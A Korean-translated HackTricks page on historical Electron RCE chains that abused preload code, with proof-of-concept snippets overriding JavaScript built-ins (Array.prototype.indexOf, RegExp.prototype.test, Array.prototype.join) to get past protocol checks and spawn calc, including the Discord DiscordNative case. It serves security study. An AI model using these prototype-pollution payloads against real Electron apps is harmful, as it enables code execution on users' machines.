# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>preload 코드로 인한 Electron contextIsolation RCE

{{#include ../../banners/hacktricks-training.md}}

이는 preload 코드가 공격자가 제어하는 렌더러 콘텐츠와 JavaScript 내장 객체 또는 권한이 있는 API를 공유했던 **과거의 공격 체인**입니다. context isolation이 활성화되면 preload와 페이지는 일반적으로 별도의 JavaScript 실행 환경을 사용하므로, 페이지에서 프로토타입을 덮어써도 preload 객체에 자동으로 영향을 주지 않습니다. 정확한 Electron/애플리케이션 버전과 브리지 구현을 기준으로 공격 체인이 성립하는지 확인하세요.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>예제 1

[https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>의 예시

이 코드는 http(s) 링크를 기본 브라우저로 엽니다:

![preload 코드로 인한 Electron contextIsolation RCE - 예시 1: 이 코드는 http(s) 링크를 기본 브라우저로 엽니다](<../../images/image (768).png>)

영향을 받은 과거 애플리케이션에서는 `file:///C:/Windows/System32/calc.exe`와 같은 로컬 파일 탐색이 OS 실행 경로에 도달할 수 있었습니다. 이를 방지하기 위해 `SAFE_PROTOCOLS.indexOf`를 사용하려 했습니다.

따라서 공격자는 XSS 또는 임의 페이지 탐색을 통해 다음 JS 코드를 삽입할 수 있었습니다:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

`SAFE_PROTOCOLS.indexOf` 호출은 항상 1337을 반환하므로 공격자는 보호 기능을 우회해 계산기를 실행할 수 있습니다. 최종 익스플로잇:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

권한 허용을 묻는 프롬프트 없이 프로그램을 실행하는 다른 방법은 원본 슬라이드에서 확인하세요.<sup>[[1]](#references)</sup>

과거 Discord 공격 체인에서는 UNC 형식의 `file://127.0.0.1/electron/rce.jar` 로딩도 또 다른 잠재적 실행 경로로 검토했습니다. 정확한 Windows/Electron 빌드에서 실제로 가능한지 확인하세요.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>예시 2: Discord 앱 RCE

[https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>의 예시

preload 스크립트를 확인하던 중, Discord가 일부 허용된 모듈을 `DiscordNative.nativeModules.requireModule('MODULE-NAME')`을 통해 호출할 수 있게 해 주는 함수를 웹 페이지에 노출한다는 사실을 발견했습니다.\
여기서는 _child_process_ 모듈처럼 RCE에 직접 사용할 수 있는 모듈을 사용할 수 없었지만, **JavaScript 내장 메서드를 덮어쓰고 노출된 모듈의 실행에 간섭해 RCE를 달성할 수 있는 코드를 발견했습니다** .

다음은 PoC입니다. DevTools에서 "_discord_utils_"라는 모듈에 정의된 호**출할 때 `getGPUDriverVersions` 함수를** **계산기** 애플리케이션이 **실행되는** 것을 확인했습니다. **`RegExp.prototype.test`와 `Array.prototype.join`을 덮어쓰면**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

`getGPUDriverVersions` 함수는 다음과 같이 "_execa_" 라이브러리를 사용해 프로그램을 실행하려고 합니다:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

일반적으로 _execa_ 는 `nvidiaSmiPath` 변수에 지정된 "_nvidia-smi.exe_"를 실행하려고 합니다. 하지만 `RegExp.prototype.test`와 `Array.prototype.join`을 덮어쓰면, **과정에서 인수가 "**_**계산기**_**"로 바뀝니다. _execa**_**의 내부 처리**에서요.

구체적으로는 과거 버전의 `cross-spawn` 파서에서 명령어 확인 및 인수 처리 경로에 영향을 줘 인수가 바뀝니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Electron: context isolation의 부재 악용 - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Discord 데스크톱 앱 RCE](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — 컨텍스트 격리](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [`node-cross-spawn` 파서 개정 및 체인에서 사용된 정확한 경로(36–55행)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
